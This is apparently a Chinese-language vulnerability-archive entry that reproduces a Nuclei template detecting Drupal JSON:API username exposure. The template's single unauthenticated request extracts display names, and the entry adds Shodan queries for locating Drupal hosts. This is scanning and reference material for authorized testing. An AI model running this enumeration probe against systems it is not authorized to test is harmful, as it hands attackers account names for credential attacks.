---
title: 'drupal-jsonapi-user-listing: Drupal JSON:API Username Listing - Detect'
cve: ''
severity: 中危
type: ''
vendor: drupal
product: Drupal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/apis/drupal-jsonapi-user-listing.yaml
biupoc_url: https://poc.biu.life/ti/p4fV4uvIx1yeRrQ7lpqBFQYXRhzyAhBtke_gUPB-fwHeVj-Fffo4ub-FV1BYPRR0-akI6G6JB4AmK9SzBbinn-JwXLFNIVrkCxmyIS_1ipPq1KvuBQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/apis/drupal-jsonapi-user-listing.yaml
- https://www.drupal.org/project/jsonapi/issues/3034162
- https://www.tenable.com/plugins/was/115074
- https://www.linkedin.com/pulse/exposing-usernames-via-drupal-jsonapi-silent-security-pandey-dc5ac
- https://medium.com/@srisowmya.nemani/unauthenticated-user-enumeration-via-drupal-json-api-9be48f412178
- https://drupal.stackexchange.com/questions/312158/how-can-i-restrict-access-to-listing-users-via-jsonapi-but-allow-users-to-edit
---

# drupal-jsonapi-user-listing: Drupal JSON:API Username Listing - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/p4fV4uvIx1yeRrQ7lpqBFQYXRhzyAhBtke_gUPB-fwHeVj-Fffo4ub-FV1BYPRR0-akI6G6JB4AmK9SzBbinn-JwXLFNIVrkCxmyIS_1ipPq1KvuBQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Drupal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Drupal JSON:API username listing was detected via the /user/user endpoint.

## PoC

```yaml
id: drupal-jsonapi-user-listing

info:
  name: Drupal JSON:API Username Listing - Detect
  author: lixts
  severity: medium
  description: Drupal JSON:API username listing was detected via the /user/user endpoint.
  reference:
    - https://www.drupal.org/project/drupal/issues/3240913
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    verified: true
    max-request: 1
    shodan-query:
      - http.component:"drupal"
      - cpe:"cpe:2.3:a:drupal:drupal"
    product: drupal
    vendor: drupal
  tags: drupal,exposure,discovery

http:
  - method: GET
    path:
      - "{{BaseURL}}/jsonapi/user/user"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - '\{"display_name":"([A-Sa-z0-9-_]+)"\}'

      - type: status
        status:
          - 200

    extractors:
      - type: json
        json:
          - '.data[].attributes.display_name'
# digest: 4a0a0047304502203df1db1aa67ccb413d429580a82df5d87ac7544b211dbdda5271ffa7338b6f19022100abb1ac7cd35158187871bb6c454b18cb00ae26c6bf7952467e43e4557085779d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_drupal-jsonapi-user-listing-drupal-json-api-username-listing-detect.yaml`](../../pocs/2025/2025_drupal-jsonapi-user-listing-drupal-json-api-username-listing-detect.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/apis/drupal-jsonapi-user-listing.yaml
- https://www.drupal.org/project/jsonapi/issues/3034162
- https://www.tenable.com/plugins/was/115074
- https://www.linkedin.com/pulse/exposing-usernames-via-drupal-jsonapi-silent-security-pandey-dc5ac
- https://medium.com/@srisowmya.nemani/unauthenticated-user-enumeration-via-drupal-json-api-9be48f412178
- https://drupal.stackexchange.com/questions/312158/how-can-i-restrict-access-to-listing-users-via-jsonapi-but-allow-users-to-edit
